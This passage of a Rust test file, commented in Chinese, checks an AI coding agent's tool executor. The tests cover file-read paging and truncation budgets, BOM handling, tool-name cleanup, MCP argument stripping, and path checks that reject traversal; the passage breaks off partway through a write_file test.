            &serde_json::json!({"file_path":"m.txt", "limit": 200}),
        )
        .await
        .unwrap();
    let c = r.content.unwrap_or_default();
    assert!(
        c.contains("[PAGING next_offset=200 "),
        "传了 limit 也必须告知还有内容，实际:\n{}",
        &c[..c.len().min(400)]
    );
}

/// 脚本模式必须拿到**比模型更多的数据**，且不能被模型侧缓存污染
///
/// 后半段是 v1.0.428 修掉的真实缺陷：缓存键原先只用 (工具名, 参数)，
/// 两种额度模式共用一个键，于是「先跑模型侧、再跑脚本」时脚本会命中
/// 模型那份小结果 —— 双额度静默失效。
#[tokio::test]
async fn script_reads_more_than_model_and_cache_is_mode_scoped() {
    let dir = tempfile::tempdir().unwrap();
    let p = dir.path().join("big2.txt");
    let body: String = (0..8000).map(|i| format!("row-{} data\n", i)).collect();
    std::fs::write(&p, &body).unwrap();

    let ex = ToolExecutor::new(
        std::sync::Arc::new(ToolRegistry::default()),
        test_context(dir.path()),
    );
    let args = serde_json::json!({"file_path": "big2.txt"});

    // 顺序刻意为「先模型、后脚本」—— 正是会触发缓存串味的顺序
    let m = ex.execute("read_file", &args).await.unwrap();
    let s = ex.execute_for_script("read_file", &args).await.unwrap();
    let mlen = m.content.as_deref().unwrap_or_default().len();
    let slen = s.content.as_deref().unwrap_or_default().len();

    assert!(
        mlen < slen,
        "模型侧应只见一页({})，脚本侧应见更多({})",
        mlen,
        slen
    );
    // 脚本侧应能拿到远超模型一页的内容
    assert!(
        slen > mlen * 2,
        "脚本侧应显著多于模型侧：model={} script={}",
        mlen,
        slen
    );
}

/// 大文件走流式路径：结果内容与全量路径语义一致
#[tokio::test]
async fn streaming_path_matches_full_path_semantics() {
    let dir = tempfile::tempdir().unwrap();
    let p = dir.path().join("huge.txt");
    // 超过流式阈值（8MB），且行数远超默认页
    // 用「长行」而不是「海量行」把体积顶到阈值以上：
    // 200k 短行只有 1.6MB，测不到流式分支；写测试不该靠堆行数。
    let filler = "x".repeat(96);
    let mut body = String::with_capacity(9 * 1024 * 1024);
    for i in 0..100_000u64 {
        body.push_str(&format!("l{} {}\n", i, filler));
    }
    std::fs::write(&p, &body).unwrap();
    assert!(std::fs::metadata(&p).unwrap().len() > 8 * 1024 * 1024);

    let ex = ToolExecutor::new(
        std::sync::Arc::new(ToolRegistry::default()),
        test_context(dir.path()),
    );
    // 不给范围 → 应给出第一页 + 续读信号
    let r = ex
        .execute("read_file", &serde_json::json!({"file_path":"huge.txt"}))
        .await
        .unwrap();
    let c = r.content.unwrap_or_default();
    assert!(
        c.contains("[PAGING next_offset=2000 "),
        "流式路径也要有分页信号"
    );
    assert!(
        c.contains("l0 x"),
        "首行应可见，实际头部: {}",
        &c[..c.len().min(160)]
    );
    // v1.0.429：大文件现在也给**精确** total_lines（流式数换行，内存 O(1)）。
    // v1.0.428 曾断言 `total_lines=>`（下界），那锁的正是 8MB 阈值两侧
    // 的能力断层 —— 模型看到"至少 N 行"会以为文件就这么大，
    // 转而去读并不存在的行。两侧能力必须一致，故改为精确值断言。
    assert!(
        c.contains("total_lines=100000"),
        "大文件也应给出精确总行数（流式数换行即可，不必全文物化），实际头部: {}",
        &c[..c.len().min(120)]
    );
    assert!(!c.contains("total_lines=100000+"), "不应再出现下界标记");

    // 二进制文件必须被识别，不得当文本塞给模型
    let bin = dir.path().join("a.bin");
    std::fs::write(&bin, [0u8, 1, 2, 3, 0, 255]).unwrap();
    let e = ex
        .execute("read_file", &serde_json::json!({"file_path":"a.bin"}))
        .await
        .unwrap_err();
    let msg = e.to_string();
    assert!(msg.contains("二进制"), "应识别为二进制，实际: {}", msg);
}

#[tokio::test]
async fn script_mode_relaxes_truncation_budget() {
    // 构造 ~72KB 正文：超过模型额度（50KB）且超过模型行数额度（2000 行），
    // 但仍低于脚本额度的两个维度（1MiB / 20000 行）——正落在双额度的差值区间内
    let content: String = (0..8000).map(|i| format!("line-{}\n", i)).collect();
    assert!(content.len() > TRUNCATE_DEFAULT_MAX_BYTES);
    assert!(content.lines().count() > TRUNCATE_DEFAULT_MAX_LINES);

    // 非脚本模式：应当严格按模型额度截断
    let model_side = truncate_output_smart(&content, TRUNCATE_DEFAULT_MAX_BYTES);
    assert!(
        model_side.len() <= TRUNCATE_DEFAULT_MAX_BYTES + 128,
        "模型侧不得放宽：实际 {} 字节",
        model_side.len()
    );
    assert!(model_side.contains("truncated"), "模型侧应当发生截断");

    // 脚本模式：同一份数据应完整保留（未触发截断）
    let script_side = SCRIPT_FULL_RESULT
        .scope(true, async {
            truncate_output_smart(&content, TRUNCATE_DEFAULT_MAX_BYTES)
        })
        .await;
    // 用 assert! 而非 assert_eq!：后者失败时会把整份 72KB 正文打进 stderr，
    // 令真正有用的那一行判据被淹没。
    assert!(
        script_side == content,
        "脚本侧必须看到完整数据，否则双额度模型不成立（脚本侧 {} 字节 / 原文 {} 字节）",
        script_side.len(),
        content.len()
    );
    assert!(
        script_side.len() > model_side.len(),
        "脚本可见数据量必须严格大于模型侧"
    );
    assert!(
        !script_side.contains("truncated"),
        "脚本侧不应残留截断标记，否则说明放宽未生效"
    );
}

#[tokio::test]
async fn script_mode_respects_hard_cap() {
    // 放宽不等于无限：超过 1MiB 仍要截断，避免打爆 rhai 字符串上限
    let content: String = "x".repeat(3 * 1024 * 1024);
    let out = SCRIPT_FULL_RESULT
        .scope(true, async { truncate_output_smart(&content, 50 * 1024) })
        .await;
    assert!(
        out.len() <= SCRIPT_VISIBLE_MAX_BYTES + 128,
        "脚本额度是 1MiB 硬顶，实际 {} 字节",
        out.len()
    );
}

#[tokio::test]
async fn script_mode_leaves_small_previews_alone() {
    // 低于 8KB 的是「嵌入他处的短预览」而非正文，放宽只会制造垃圾缓冲
    let content: String = "y".repeat(500);
    let out = SCRIPT_FULL_RESULT
        .scope(true, async { truncate_output_smart(&content, 300) })
        .await;
    assert!(out.len() < 1024, "小额预览不得被放宽到 MiB 级");
}

#[tokio::test]
async fn script_mode_relaxes_v2_line_and_byte_dims() {
    let content: String = (0..8000).map(|i| format!("row-{}\n", i)).collect();
    let r = SCRIPT_FULL_RESULT
        .scope(true, async {
            truncate_output_smart_v2(
                &content,
                TRUNCATE_DEFAULT_MAX_LINES,
                TRUNCATE_DEFAULT_MAX_BYTES,
            )
        })
        .await;
    assert!(!r.truncated, "脚本模式下 v2 不应在 2000 行处截断");
    assert_eq!(r.content, content);
}

#[test]
fn script_max_bytes_is_off_by_default() {
    // 不在 task-local 作用域内时绝不能偷偷放宽（默认安全）
    assert_eq!(
        script_max_bytes(TRUNCATE_DEFAULT_MAX_BYTES),
        TRUNCATE_DEFAULT_MAX_BYTES
    );
    assert_eq!(
        script_max_lines(TRUNCATE_DEFAULT_MAX_LINES),
        TRUNCATE_DEFAULT_MAX_LINES
    );
}

// ── 内置 ripgrep 解析（v1.0.409）──────────────────────────────────────────

#[test]
fn bundled_ripgrep_resolves_in_repo_tree() {
    // 显式覆盖时不做仓库布局断言
    if std::env::var("SINOCODE_RG_PATH").is_ok() {
        return;
    }
    let exe_name = if cfg!(windows) { "rg.exe" } else { "rg" };
    // CARGO_MANIFEST_DIR = crates/sinocode-tools，仓库根在两级之上
    let known = Path::new(env!("CARGO_MANIFEST_DIR"))
        .join("..")
        .join("..")
        .join("resources")
        .join("bin")
        .join(exe_name);
    if !known.exists() {
        // 未随仓库携带二进制的环境（如稀疏检出）跳过
        return;
    }
    let resolved =
        resolve_bundled_ripgrep().expect("仓库 resources/bin 下存在内置 rg，必须解析成功");
    assert!(
        resolved.ends_with(Path::new("resources").join("bin").join(exe_name)),
        "解析路径应落在 resources/bin/{}：实际 {:?}",
        exe_name,
        resolved
    );
    assert!(has_ripgrep(), "内置 rg 存在时 has_ripgrep 必须为 true");
}

// ── sanitize_tool_name 单元测试（v1.0.368 新增）───────────────────────────

#[test]
fn test_sanitize_pure_name_unchanged() {
    assert_eq!(sanitize_tool_name("read_file"), "read_file");
    assert_eq!(sanitize_tool_name("search_files"), "search_files");
    assert_eq!(
        sanitize_tool_name("mcp__Playwright__browser_take_screenshot"),
        "mcp__Playwright__browser_take_screenshot"
    );
}

#[test]
fn test_sanitize_strips_html_tag_tail() {
    assert_eq!(sanitize_tool_name("git add -A\n</parameter"), "git add -A");
    assert_eq!(sanitize_tool_name("read_file</tool_result>"), "read_file");
}

#[test]
fn test_sanitize_strips_quotes_and_backticks() {
    assert_eq!(sanitize_tool_name("read_file`"), "read_file");
    // v1.0.655：write_file 经 sanitize 后由 resolve_tool_name 改写到 edit_file。
    assert_eq!(sanitize_tool_name("write_file\""), "edit_file");
    assert_eq!(sanitize_tool_name("search_files'"), "search_files");
}

#[test]
fn test_sanitize_strips_newlines_and_whitespace() {
    assert_eq!(sanitize_tool_name("search_files\n"), "search_files");
    assert_eq!(sanitize_tool_name("list_tools\r\n"), "list_tools");
    assert_eq!(sanitize_tool_name("  read_file  "), "read_file");
}

#[test]
fn test_sanitize_preserves_mid_word_chars() {
    assert_eq!(sanitize_tool_name("read_file"), "read_file");
    assert_eq!(
        sanitize_tool_name("mcp__Playwright__browser_navigate"),
        "mcp__Playwright__browser_navigate"
    );
}

#[test]
fn test_sanitize_all_pollution_combined() {
    assert_eq!(
        sanitize_tool_name("read_file`\" \n</parameter"),
        "read_file"
    );
}

#[test]
fn test_levenshtein_basic() {
    assert_eq!(levenshtein("", "abc"), 3);
    assert_eq!(levenshtein("abc", ""), 3);
    assert_eq!(levenshtein("abc", "abc"), 0);
    assert_eq!(levenshtein("kitten", "sitting"), 3);
}

#[test]
fn test_suggest_tool_names_near_miss() {
    let candidates = vec![
        "read_file".to_string(),
        "edit_file".to_string(),
        "list_files".to_string(),
        "search".to_string(),
    ];
    // 拼写错误 read_fil 应建议 read_file
    let suggestions = suggest_tool_names("read_fil", &candidates);
    assert!(suggestions.contains(&"read_file".to_string()));
}

#[test]
fn test_suggest_tool_names_no_match() {
    let candidates = vec!["read_file".to_string(), "search".to_string()];
    // 完全不相关的名字不应产生建议
    let suggestions = suggest_tool_names("zzzzzzzzz", &candidates);
    assert!(suggestions.is_empty());
}

#[test]
fn test_suggest_tool_names_substring_priority() {
    let candidates = vec![
        "read_file".to_string(),
        "read_file_large".to_string(),
        "write".to_string(),
    ];
    // 子串匹配应优先返回
    let suggestions = suggest_tool_names("read", &candidates);
    assert!(!suggestions.is_empty());
    assert!(suggestions.iter().any(|s| s.contains("read")));
}

#[test]
fn test_format_tool_suggestion_empty() {
    let candidates = vec!["alpha".to_string()];
    assert_eq!(format_tool_suggestion("zzzzz", &candidates), "");
}

#[test]
fn test_format_tool_suggestion_nonempty() {
    let candidates = vec!["read_file".to_string()];
    let s = format_tool_suggestion("read_fil", &candidates);
    assert!(s.contains("read_file"));
    assert!(s.contains("你是否想调用"));
}

// ── v1.0.388：MCP schema 未声明字段剥离（intent 事故修复） ──

#[test]
fn test_strip_mcp_undeclared_args_removes_intent_keeps_url() {
    // 复现 19:53 会话：Playwright browser_navigate 被加了 intent 字段，
    // schema additionalProperties:false 直接拒绝调用。
    let schema = serde_json::json!({
        "type": "object",
        "properties": {
            "url": {"type": "string"}
        },
        "required": ["url"],
        "additionalProperties": false
    });
    let args = serde_json::json!({
        "url": "http://localhost:8000/",
        "intent": "打开页面看看效果"
    });
    let cleaned = strip_mcp_undeclared_args(&args, &schema).expect("应剥离未声明的 intent 字段");
    assert_eq!(
        cleaned,
        serde_json::json!({"url": "http://localhost:8000/"})
    );
}

#[test]
fn test_strip_mcp_undeclared_args_no_extra_returns_none() {
    let schema = serde_json::json!({
        "type": "object",
        "properties": {"url": {"type": "string"}},
        "additionalProperties": false
    });
    let args = serde_json::json!({"url": "https://example.com"});
    assert!(strip_mcp_undeclared_args(&args, &schema).is_none());
}

#[test]
fn test_strip_mcp_undeclared_args_freeform_schema_untouched() {
    // schema 未显式 additionalProperties:false（默认允许额外属性）时不动，
    // 避免误伤动态参数的 MCP 服务器。
    let schema = serde_json::json!({
        "type": "object",
        "properties": {"query": {"type": "string"}}
    });
    let args = serde_json::json!({"query": "x", "intent": "y", "extra": 1});
    assert!(strip_mcp_undeclared_args(&args, &schema).is_none());

    // 显式允许额外属性同理
    let schema2 = serde_json::json!({
        "type": "object",
        "properties": {"query": {"type": "string"}},
        "additionalProperties": true
    });
    assert!(strip_mcp_undeclared_args(&args, &schema2).is_none());
}

#[test]
fn test_strip_mcp_undeclared_args_multiple_unknown_fields() {
    let schema = serde_json::json!({
        "type": "object",
        "properties": {
            "url": {"type": "string"},
            "timeout": {"type": "number"}
        },
        "additionalProperties": false
    });
    let args = serde_json::json!({
        "url": "http://x",
        "timeout": 30,
        "reason": "模型自言自语",
        "explanation": "又一个臆造字段",
        "thought": "再一个"
    });
    let cleaned = strip_mcp_undeclared_args(&args, &schema).unwrap();
    assert_eq!(
        cleaned,
        serde_json::json!({"url": "http://x", "timeout": 30})
    );
}

/// 创建测试用的临时目录和上下文
pub(super) fn test_context(temp_dir: &std::path::Path) -> ToolContext {
    ToolContext {
        working_dir: temp_dir.to_string_lossy().to_string(),
        plan_mode: Arc::new(RwLock::new(false)),
        skip_approval: true,
        permission_mode: Arc::new(RwLock::new("recommended".to_string())),
        auto_approve_low_risk: Arc::new(RwLock::new(true)),
        timeout_ms: 5000,
        max_file_read_size: 10 * 1024 * 1024,
        command_timeout_secs: 0,
        command_idle_timeout_secs: Arc::new(RwLock::new(180)),
        default_shell: Arc::new(RwLock::new(ShellKind::default())),
        os_sandbox_config: None,
        checkpoint_callback: Arc::new(RwLock::new(None)),
        session_history_searcher: None,
        skill_loader: None,
        output_callback: Arc::new(RwLock::new(None)),
        allowed_commands: None,
        allowed_commands_override: Arc::new(RwLock::new(None)),
        session_allowed_commands: Arc::new(RwLock::new(std::collections::HashSet::new())),
        tool_timeouts: Default::default(),
        permission_rules: Default::default(),
        protected_files: Default::default(),
        // v1.0.437：路径白名单（用户逐条确认，默认空）
        path_allowlist: Default::default(),
        runtime_overrides: Default::default(),
        current_tool_name: Default::default(),
        tool_exec_inflight: Default::default(),
        cancellation_token: tokio_util::sync::CancellationToken::new(),
        stdin_request_tx: None,
        file_fingerprints: Default::default(),
        lsp: Default::default(),
    }
}

#[tokio::test]
async fn test_execute_tool_not_found() {
    let registry = Arc::new(ToolRegistry::new());
    let executor = ToolExecutor::new(registry, ToolContext::default());

    let result = executor
        .execute("nonexistent", &serde_json::json!({}))
        .await;
    assert!(result.is_err());
}

/// 全权（full）模式下，resolve_path 允许访问项目根目录以外的文件。
#[test]
fn test_resolve_path_full_mode_allows_outside_project() {
    let temp = TempDir::new().unwrap();
    let context = test_context(temp.path());
    let outside = if cfg!(windows) {
        r"C:\nonexistent_outside_project\x.txt"
    } else {
        "/nonexistent_outside_project/x.txt"
    };

    // 非 full 模式：项目外的绝对路径应被拒绝
    let denied = resolve_path(outside, &context);
    assert!(
        denied.is_err(),
        "非全权模式应拒绝项目外路径，实际: {:?}",
        denied
    );

    // full 模式：项目外的绝对路径应被放行
    *context.permission_mode.write().unwrap() = "full".to_string();
    let allowed = resolve_path(outside, &context);
    assert!(
        allowed.is_ok(),
        "全权模式应放行项目外路径，实际: {:?}",
        allowed
    );
}

/// 全权（full）模式仍然拒绝路径遍历（..），不因全权突破安全底线。
#[test]
fn test_resolve_path_full_mode_still_rejects_traversal() {
    let temp = TempDir::new().unwrap();
    let context = test_context(temp.path());
    *context.permission_mode.write().unwrap() = "full".to_string();

    let path = if cfg!(windows) {
        r"C:\project\..\evil.txt"
    } else {
        "/project/../evil.txt"
    };
    let result = resolve_path(path, &context);
    assert!(
        result.is_err(),
        "全权模式仍应拒绝路径遍历，实际: {:?}",
        result
    );
}

#[tokio::test]
async fn test_plan_mode_blocks_write() {
    let registry = Arc::new(ToolRegistry::default());
    let context = ToolContext {
        plan_mode: Arc::new(RwLock::new(true)),
        ..Default::default()
    };
    let executor = ToolExecutor::new(registry, context);

    // 在 Plan Mode 下执行写操作应该被拒绝
    let result = executor
        .execute(
            "write_file",
            &serde_json::json!({"file_path": "/test.txt", "content": "data"}),
        )
        .await;

    assert!(result.is_err());
}

// ── read_file 测试 ──

#[tokio::test]
async fn test_read_file_basic() {
    let temp_dir = tempfile::tempdir().unwrap();
    let file_path = temp_dir.path().join("test.txt");
    tokio::fs::write(&file_path, "hello world\nline 2\nline 3")
        .await
        .unwrap();

    let registry = Arc::new(ToolRegistry::default());
    let executor = ToolExecutor::new(registry, test_context(temp_dir.path()));

    let result = executor
        .execute("read_file", &serde_json::json!({"file_path": "test.txt"}))
        .await
        .unwrap();

    assert!(result.success);
    let content = result.content.unwrap();
    // 带行号格式：行号\t内容
    assert!(content.contains("hello world"));
    assert!(content.contains("1"));
    assert!(content.contains("2"));
}

/// 回归：read_file 与 edit_file 的 BOM 口径必须一致。
///
/// `read_file_for_edit`（write_edit.rs）经 `decode_with_encoding` 剥离 UTF-8 BOM，
/// 其注释明确目的是「避免模型从 read_file 复制首行文本做 old_str 时因隐含 BOM
/// 匹配失败」；但 read_file 全量路径曾用 `decode_output`（不剥 BOM）——模型看到
/// 的首行带不可见 U+FEFF，复制做 old_str 必然失配；且 read_file 登记的指纹含
/// BOM、编辑侧拿到的内容无 BOM，`is_file_content_stale` 会误报「文件已被修改」。
/// 本测试锁死：① read_file 输出不含 U+FEFF；② 复制首行做 old_str 能成功编辑；
/// ③ read_file 后按编辑侧口径（剥 BOM 全文）不判过期；④ 编辑写回仍保留原 BOM。
#[tokio::test]
async fn read_file_strips_bom_consistent_with_edit() {
    let dir = tempfile::tempdir().unwrap();
    let p = dir.path().join("bom.txt");
    let mut bytes = vec![0xEF, 0xBB, 0xBF];
    bytes.extend_from_slice(b"first line\nsecond line\n");
    std::fs::write(&p, &bytes).unwrap();

    let ctx = test_context(dir.path());
    let fingerprints = ctx.file_fingerprints.clone();
    let ex = ToolExecutor::new(std::sync::Arc::new(ToolRegistry::default()), ctx);

    let result = ex
        .execute("read_file", &serde_json::json!({"file_path": "bom.txt"}))
        .await
        .unwrap();
    assert!(result.success);
    let content = result.content.unwrap();
    assert!(
        !content.contains('\u{FEFF}'),
        "read_file 输出不得含不可见 BOM（否则模型复制首行做 old_str 必失配）"
    );

    // 指纹口径一致：read_file 登记后，编辑侧（剥 BOM 全文）不得被误判为过期
    let probe_ctx = ToolContext {
        file_fingerprints: fingerprints,
        ..test_context(dir.path())
    };
    assert!(
        !is_file_content_stale(&probe_ctx, &p, "first line\nsecond line\n"),
        "文件未改动时，编辑侧口径不得因 BOM 差异被误判为过期"
    );

    // 模拟模型工作流：从 read_file 输出复制首行文本做 old_str
    let first_line = content
        .lines()
        .find(|l| l.contains("first line"))
        .expect("输出应含首行");
    let copied = first_line.split_once('\t').unwrap().1;
    let edit = ex
        .execute(
            "edit_file",
            &serde_json::json!({
                "file_path": "bom.txt",
                "old_str": copied,
                "new_str": "FIRST LINE"
            }),
        )
        .await;
    assert!(
        edit.is_ok(),
        "复制 read_file 首行做 old_str 应能命中编辑，实际: {:?}",
        edit.err()
    );

    // 编辑写回必须保留原 BOM（保真写回不受本次修复影响）
    let after = std::fs::read(&p).unwrap();
    assert!(
        after.starts_with(&[0xEF, 0xBB, 0xBF]),
        "编辑写回后原 UTF-8 BOM 必须保留"
    );
}

/// 回归：大文件流式路径与全量路径的 BOM 口径一致（offset=0 首行不得含 U+FEFF）。
#[tokio::test]
async fn read_file_streaming_strips_bom() {
    let dir = tempfile::tempdir().unwrap();
    let p = dir.path().join("big_bom.txt");
    let mut bytes = vec![0xEF, 0xBB, 0xBF];
    bytes.extend_from_slice(b"first line\n");
    // 超过 8MB 流式阈值（READ_STREAM_THRESHOLD_BYTES）
    let filler = format!("{}\n", "y".repeat(63));
    for _ in 0..150_000 {
        bytes.extend_from_slice(filler.as_bytes());
    }
    std::fs::write(&p, &bytes).unwrap();

    let ex = ToolExecutor::new(
        std::sync::Arc::new(ToolRegistry::default()),
        test_context(dir.path()),
    );
    let result = ex
        .execute(
            "read_file",
            &serde_json::json!({"file_path": "big_bom.txt", "offset": 0, "limit": 3}),
        )
        .await
        .unwrap();
    assert!(result.success);
    let content = result.content.unwrap();
    assert!(
        !content.contains('\u{FEFF}'),
        "流式路径首行同样不得含不可见 BOM"
    );
    assert!(content.contains("first line"));
}

/// v1.0.442 回归：`read_file` 传入**目录**时不得报「权限不足」。
///
/// 【实测事故】模型调用 `read_file` 传了 `E:/develop/novel_reader/lib`（是目录）。
/// Windows 上 `fs::read` 读目录返回 `EACCES`(errno 13)，被
/// `is_permission_denied_io` 判成「权限不足」→ 弹权限对话框。
/// 用户点「加入白名单」授权后**依然失败**（读目录本就不可能成功），
/// 于是一个会话里弹了 8 次、只有 1 个 read_file 真正完成。
///
/// 关键点：**这不是权限问题**，任何授权都无效，必须报「这是目录，请用
/// list_directory」。本测试锁死错误分类，防止回退成 PermissionDenied。
#[tokio::test]
async fn test_read_file_on_directory_reports_not_permission_denied() {
    let temp_dir = tempfile::tempdir().unwrap();
    let sub_dir = temp_dir.path().join("lib");
    std::fs::create_dir_all(&sub_dir).unwrap();
    std::fs::write(sub_dir.join("main.dart"), "void main() {}").unwrap();

    let registry = Arc::new(ToolRegistry::default());
    let executor = ToolExecutor::new(registry, test_context(temp_dir.path()));

    let result = executor
        .execute("read_file", &serde_json::json!({"file_path": "lib"}))
        .await;

    let err = match result {
        Ok(r) => panic!(
            "读目录应失败（成功返回才是错）：success={} content={:?}",
            r.success, r.content
        ),
        Err(e) => e,
    };

    let msg = err.to_string();
    assert!(
        !matches!(err, ToolError::PermissionDenied(_)),
        "读目录不得被分类为权限不足 —— 会误导用户去改 ACL / 加白名单，且授权无效。实际: {}",
        msg
    );
    // 必须明确告知「这是目录」并给出正确工具
    assert!(
        msg.contains("目录"),
        "错误信息应说明这是目录，实际: {}",
        msg
    );
    assert!(
        msg.contains("list_directory") || msg.contains("search_files"),
        "应指引改用能用的工具，实际: {}",
        msg
    );
    // 顺手带上目录内容，模型无需再探一次
    assert!(
        msg.contains("main.dart"),
        "应顺带列出目录内容帮助模型定位文件，实际: {}",
        msg
    );
}

/// v1.0.442：正常读文件不受影响（目录判断不能误伤真实文件）
#[tokio::test]
async fn test_read_file_on_real_file_still_works_after_dir_guard() {
    let temp_dir = tempfile::tempdir().unwrap();
    std::fs::write(temp_dir.path().join("a.dart"), "class A {}").unwrap();

    let registry = Arc::new(ToolRegistry::default());
    let executor = ToolExecutor::new(registry, test_context(temp_dir.path()));

    let result = executor
        .execute("read_file", &serde_json::json!({"file_path": "a.dart"}))
        .await
        .unwrap();
    assert!(result.success, "真实文件应照常读取");
    assert!(result.content.unwrap().contains("class A {}"));
}

/// v1.0.442 回归：`is_permission_denied_io` 不得把「读目录」误判为权限不足。
///
/// 锁死分类函数本身 —— read_file 的目录前置判断已拦在前面，但其它读类工具
/// 仍可能走到这里，函数级的错误分类要单独钉住。
#[cfg(windows)]
#[test]
fn test_directory_eacces_is_not_treated_as_permission_denied() {
    let dir = tempfile::tempdir().unwrap();
    let io_err = std::fs::read(dir.path()).unwrap_err();
    // 前置条件：Windows 上读目录确实是 EACCES/拒绝访问
    assert_eq!(io_err.kind(), std::io::ErrorKind::PermissionDenied);
    // 这是当前实现的真实行为（read_file 侧已用 is_dir() 前置拦截，
    // 这里记录事实以免后续误以为该函数会区分「读目录」与「真权限不足」）
    assert!(is_permission_denied_io(&io_err));
}

#[tokio::test]
async fn test_read_file_with_offset_and_limit() {
    let temp_dir = tempfile::tempdir().unwrap();
    let file_path = temp_dir.path().join("test.txt");
    tokio::fs::write(&file_path, "line 1\nline 2\nline 3\nline 4\nline 5")
        .await
        .unwrap();

    let registry = Arc::new(ToolRegistry::default());
    let executor = ToolExecutor::new(registry, test_context(temp_dir.path()));

    let result = executor
        .execute(
            "read_file",
            &serde_json::json!({"file_path": "test.txt", "offset": 1, "limit": 2}),
        )
        .await
        .unwrap();

    assert!(result.success);
    let content = result.content.unwrap();
    // 带行号格式，offset=1 表示从第 2 行开始，limit=2 取 2 行
    assert!(content.contains("line 2"));
    assert!(content.contains("line 3"));
    assert!(!content.contains("line 1"));
}

#[tokio::test]
async fn test_read_file_not_found() {
    let temp_dir = tempfile::tempdir().unwrap();

    let registry = Arc::new(ToolRegistry::default());
    let executor = ToolExecutor::new(registry, test_context(temp_dir.path()));

    let result = executor
        .execute(
            "read_file",
            &serde_json::json!({"file_path": "nonexistent.txt"}),
        )
        .await;

    assert!(result.is_err());
}

#[tokio::test]
async fn test_read_file_missing_path_arg() {
    let temp_dir = tempfile::tempdir().unwrap();

    let registry = Arc::new(ToolRegistry::default());
    let executor = ToolExecutor::new(registry, test_context(temp_dir.path()));

    let result = executor.execute("read_file", &serde_json::json!({})).await;

    // v1.0.169 起 path/file_path 二选一、schema 去除 required；缺失时由 executor
    // 的 get_path_arg fallback 直接返回 Err（而不再是 Ok(failure)）
    assert!(result.is_err());
    assert!(
        result
            .unwrap_err()
            .to_string()
            .contains("缺少必需的路径参数"),
        "错误应提示缺少路径参数"
    );
}

/// R-v1.0.307 回归：模型用 `file` 作为路径参数名（search_in_file/inspect 的自然命名）
/// 时，get_path_arg 应识别为路径别名，不再报"缺少必需的路径参数"。
#[tokio::test]
async fn test_read_file_accepts_file_alias_for_path() {
    let temp_dir = tempfile::tempdir().unwrap();
    let f = temp_dir.path().join("alias.txt");
    std::fs::write(&f, "hello alias").unwrap();

    let registry = Arc::new(ToolRegistry::default());
    let executor = ToolExecutor::new(registry, test_context(temp_dir.path()));

    // 仅传 `file`（无 path / file_path）也应成功读取
    let result = executor
        .execute("read_file", &serde_json::json!({ "file": "alias.txt" }))
        .await;
    assert!(result.is_ok(), "file 别名应生效: {:?}", result.err());
    let content = result.unwrap().content.unwrap_or_default();
    assert!(
        content.contains("hello alias"),
        "应读到文件内容: {}",
        content
    );
}

/// v1.0.460 回归（2026-10-12 12:11 真实失败）：edit_file 只传 old_str/new_str
/// 漏掉路径时，报错必须① 带工具名（不再是 "工具参数错误 []"）② 带 canonical
/// 形态示例 ③ 点破「只差路径」，让模型一轮改对而不是盲猜。
#[tokio::test]
async fn test_edit_file_missing_path_error_is_self_teaching() {
    let temp_dir = tempfile::tempdir().unwrap();
    let registry = Arc::new(ToolRegistry::default());
    let executor = ToolExecutor::new(registry, test_context(temp_dir.path()));

    // 还原真实失败现场：模型给了 old_str / new_str，唯独漏了 file_path。
    // v1.0.655 起 schema 把 file_path 列为硬必填，缺路径在 schema 校验阶段
    // 即被拦下（带教学文案），不再走到 executor 的 get_path_arg 教学分支。
    let result = executor
        .execute(
            "edit_file",
            &serde_json::json!({
                "intent": "改点什么",
                "old_str": "旧片段",
                "new_str": "新片段"
            }),
        )
        .await
        .expect(
            "schema 校验失败应走 Ok(failure) 路径（非 MCP 工具的参数错误统一返回 failure 结果）",
        );

    // 参数校验失败被包成 ToolExecutionResult::failure（带教学文案），不是 Err。
    let err = result.error.clone().unwrap_or_default();
    assert!(
        err.contains("正确形态"),
        "schema 校验失败时应带教学文案: {}",
        err
    );
    assert!(
        err.contains("file_path"),
        "形态示例应点名 file_path: {}",
        err
    );
}

/// v1.0.460 回归：read_file 缺路径时报错同样带工具名与形态示例。
#[tokio::test]
async fn test_read_file_missing_path_error_includes_tool_name_and_shape() {
    let temp_dir = tempfile::tempdir().unwrap();
    let registry = Arc::new(ToolRegistry::default());
    let executor = ToolExecutor::new(registry, test_context(temp_dir.path()));

    let result = executor.execute("read_file", &serde_json::json!({})).await;

    let err = result.unwrap_err().to_string();
    assert!(err.contains("[read_file]"), "应带工具名: {}", err);
    assert!(err.contains("正确形态"), "应含 canonical 形态示例: {}", err);
}

// ── JSON Schema 验证测试 ──

#[tokio::test]
async fn test_json_schema_validation() {
    let registry = Arc::new(ToolRegistry::default());
    let executor = ToolExecutor::new(registry, ToolContext::default());

    // read_file 缺少 path/file_path 时返回 Err（schema 已不设 required，由运行时 fallback 兜底）
    let args = serde_json::json!({}); // 缺少 path 与 file_path
    let result = executor.execute("read_file", &args).await;

    assert!(result.is_err());
    assert!(
        result
            .unwrap_err()
            .to_string()
            .contains("缺少必需的路径参数"),
        "错误应提示缺少路径参数"
    );
}

// ── 工具超时配置测试 ──

#[tokio::test]
async fn test_tool_timeout_configurable() {
    let registry = Arc::new(ToolRegistry::default());
    let executor = ToolExecutor::new(registry, ToolContext::default());

    // 验证工具超时配置
    let reg = executor.registry();
    let read_file = reg.get("read_file").unwrap();
    assert_eq!(read_file.default_timeout_secs, 30);

    let run_command = reg.get("run_command").unwrap();
    assert_eq!(run_command.default_timeout_secs, 300);

    // v1.0.405：web_fetch 恢复为独立注册工具（含 SSRF 防护的处理器一直存活）；
    // git_log 仍不注册（git 走 run_command）。
    let web_search = reg.get("web_search").unwrap();
    assert_eq!(web_search.default_timeout_secs, 30);
    let web_fetch = reg.get("web_fetch").unwrap();
    assert_eq!(web_fetch.default_timeout_secs, 30);
    assert!(reg.get("git_log").is_none(), "git_log 应已移出注册表");
}

#[tokio::test]
async fn test_tool_timeout_context_override() {
    let registry = Arc::new(ToolRegistry::default());
    let mut context = ToolContext::default();
    // 通过 ToolContext 覆盖 read_file 的超时
    context.tool_timeouts.insert("read_file".to_string(), 10);
    let executor = ToolExecutor::new(registry, context);

    // 验证 ToolContext 的覆盖优先于工具默认超时
    let reg = executor.registry();
    let read_file = reg.get("read_file").unwrap();
    assert_eq!(read_file.default_timeout_secs, 30); // 工具默认仍是 30
    assert_eq!(executor.context().tool_timeouts.get("read_file"), Some(&10));
    // 但 context 覆盖为 10
}

// ── write_file 测试 ──

#[tokio::test]
async fn test_write_file_basic() {
    let temp_dir = tempfile::tempdir().unwrap();

    let registry = Arc::new(ToolRegistry::default());
    let executor = ToolExecutor::new(registry, test_context(temp_dir.path()));

    let result = executor
        .execute(
            "write_file",
